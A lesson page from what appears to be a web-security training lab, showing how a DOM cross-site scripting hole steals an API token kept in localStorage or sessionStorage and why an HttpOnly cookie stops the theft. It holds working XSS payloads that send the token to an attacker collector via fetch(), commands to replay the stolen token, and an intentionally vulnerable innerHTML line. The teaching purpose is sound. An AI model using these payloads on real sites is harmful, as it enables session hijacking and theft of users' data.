---
id: token-in-localstorage
category: A02
vulnerability: Client-side storage
title: An API token any script can read
target: portal
entry: app/login
modes: vulnerable, naive, fixed
order: 90
cwe: CWE-922
severity: 4
severity_reason: One script on one page sends a signed-in customer's API token to the attacker, who then reads that customer's invoices from their own machine for as long as the token lives
summary-vulnerability: The app keeps its API token in `localStorage`, where any script of the origin reads it, and the help page writes the search text with `innerHTML`.
summary-exploit: A help link runs an `onerror` script in Erik's page that sends his token to the attacker, who uses it in the API console as Erik.
summary-fix: Fixed keeps the token in an `HttpOnly` cookie that scripts cannot read, so the same XSS finds nothing to steal.
guide-3-highlight: "sub": "erik.lund"
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html#local-storage
source: portal/src/variants/token-in-localstorage
---

## What

The Nordvik customer app (beta) is a small page that signs in through the token API and lists the
customer's invoices. After the sign-in it has to remember the **API token**, and it has to choose where:
`localStorage`, `sessionStorage` or a cookie. This lesson is about that choice. A browser's storage
belongs to the **origin**, not to the script that wrote into it: any script that runs on the page can read it.

The way in is not the lesson. The app's **help page** writes the search term from the address into the page
as HTML, a DOM cross-site scripting hole (A03), and it is there in all three parts on purpose: it is the
vector. What the three parts change is **where the token lives**, and so what the script gets.

The victim is Erik, played by the **victim bot**: it signs in to the app and opens a help link the attacker
sent. The attacker's script reports to the collector, `{{collector}}`. The Victim pane is the attacker's
own browser, as in the last lessons.

## Demo

Every link below carries the same small script in the `q` part of the address. It takes the first value
in the page's storage, which is the app's token, and sends it to the collector. In each part, the bot signs
Erik in to the app, then opens the link.

**1. Vulnerable.** The app keeps the token in `localStorage`. Erik opens the attacker's link:

```victim-bot
erik-opens-help-link help#q=<img/src="x"/onerror="fetch(`//{{collector}}/c?t=${Object.values(localStorage)[0]}`)">
```

The help page showed Erik a broken image and nothing else. The collector got a request from the page with
Erik's token in it. It is a JSON Web Token, signed by the portal, and good for an hour from anywhere. The attacker
takes it from the log and stashes it for the page that stands in for their own browser (the helper prints how
long it is):

```attacker-terminal
grep -o 't=[^ ]*' ~/collector.log | tail -1 | cut -c3- | /opt/tools/use-cookie.py token-in-localstorage/vulnerable
```

```attacker-web
phish/use-cookie-token-in-localstorage
```

The portal's **Try it** console holds Erik's token, decoded beside the field: `"sub": "erik.lund"`. Press **Get
invoices**: Erik's invoices, from the API, with no password and no sign-in.

**2. Naive fix.** Switch to *Naive fix* (press `2`). The developer reads that `sessionStorage` is "cleared when
the tab closes" and moves the token there. Erik opens the same link:

```victim-bot
erik-opens-help-link help#q=<img/src="x"/onerror="fetch(`//{{collector}}/c?t=${Object.values(localStorage)[0]}`)">
```

```attacker-terminal
grep -F '/c?t=' ~/collector.log | tail -n 1 | cut -c1-110
```

`t=undefined`: there is nothing in `localStorage` any more. The script runs in the tab, though, and the tab is
exactly where `sessionStorage` lives. The same link, with `sessionStorage`:

```victim-bot
erik-opens-help-link help#q=<img/src="x"/onerror="fetch(`//{{collector}}/c?t=${Object.values(sessionStorage)[0]}`)">
```

```attacker-terminal
grep -o 't=[^ ]*' ~/collector.log | tail -1 | cut -c3- | /opt/tools/use-cookie.py token-in-localstorage/naive
```

```attacker-web
phish/use-cookie-token-in-localstorage
```

Press **Get invoices**: Erik's invoices again. The token was only in a different drawer.

**3. Fixed.** Switch to *Fixed* (press `3`). The app no longer holds the token at all: the sign-in sets it as a
cookie the browser sends and no script can read. Erik opens the link that read `sessionStorage` last time:

```victim-bot
erik-opens-help-link help#q=<img/src="x"/onerror="fetch(`//{{collector}}/c?t=${Object.values(sessionStorage)[0]}`)">
```

The run succeeds, which means Erik signed in on the app page and it worked for him. The script ran too, and found
nothing to send: the stash says `undefined` is 9 characters long.

```attacker-terminal
grep -o 't=[^ ]*' ~/collector.log | tail -1 | cut -c3- | /opt/tools/use-cookie.py token-in-localstorage/fixed
```

```attacker-web
phish/use-cookie-token-in-localstorage
```

The console's field holds the word `undefined`, and says `Not a JSON Web Token`. **Get invoices** answers
`401 Unauthorized`: the attacker has no token to use from their own machine. (The console sends only what is in
its field, never a cookie, so this is what that value gets.)

## Why

The flaw is where the app puts the token after the sign-in:

```ts
export const store: TokenStore = "local";
```

The page's script (`app.js`) reads that setting and writes the token with `localStorage.setItem`. From then on
every script of the origin sees it, the app's own and any that gets in. The page that lets one in is the
help page, and its line is the vector, in every part:

```js
results.innerHTML = "No results for " + q;
```

- **Storage has no owner but the origin.** `localStorage` and `sessionStorage` answer to any script on the
  page, whoever wrote it. A hole anywhere on the origin (a help search, a third-party script, a
  compromised dependency) reads the token.
- **It also lasts.** `localStorage` keeps the token until someone clears it, long after the tab was closed.
  The token is a bearer token: whoever holds it *is* the customer for its hour, from any machine.

The naive fix changes the one word:

```ts
export const store: TokenStore = "session";
```

- **A shorter life is not a smaller audience.** `sessionStorage` is cleared when the tab closes and is
  per tab. The script that runs in the tab, which is the one the attacker needs, sees it all the same.

## Fix

`fixed.ts` keeps the token out of the page's reach:

```ts
export const store: TokenStore = "cookie";
```

and the API takes it from that cookie alone:

```ts
p.router.use(tokenApi(deps, appScheme(), { cookie: true }));
```

- **`HttpOnly`.** The sign-in (`api/v2/session`) answers with `Set-Cookie: nordvik_app_token=…; HttpOnly;
  SameSite=Strict; Path=/v/token-in-localstorage/fixed/`. The browser sends it; `document.cookie` does not list
  it; no script, the app's or an attacker's, can read it or send it anywhere.
- **`SameSite=Strict`, and the cookie only.** A page of another site cannot make the browser send it, and the
  API ignores an `Authorization` header: a token the attacker holds, in a header, opens nothing.
- **What it does not fix is the hole.** The help page still has its XSS (it is in this part on purpose).
  Fixing that is A03's lesson: encode the term, or set it with `textContent`.
- On a real site the cookie also carries `Secure` (here the lab runs over plain HTTP) and a short life.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- A script on the page can read whatever the page can: `localStorage`, `sessionStorage`, and any token
  kept in script. Don't keep bearer tokens or session secrets there; keep them in an `HttpOnly` cookie.
- `HttpOnly` stops the token being **taken away**. It is not an XSS fix: while Erik has the page open, an XSS
  still runs as Erik, in his browser, and can send requests that carry his cookie (read his invoices, change his
  address, make a payment) and show them to the attacker. Fix the XSS as well, and add a Content Security Policy.
- A token that was stolen is the customer for as long as it lives: keep tokens short-lived, and check them
  on the server, as the JWT lessons did.
- Weakness: [CWE-922: Insecure Storage of Sensitive Information](https://cwe.mitre.org/data/definitions/922.html).
- Further reading: the [OWASP HTML5 Security Cheat Sheet, Local Storage](https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html#local-storage).
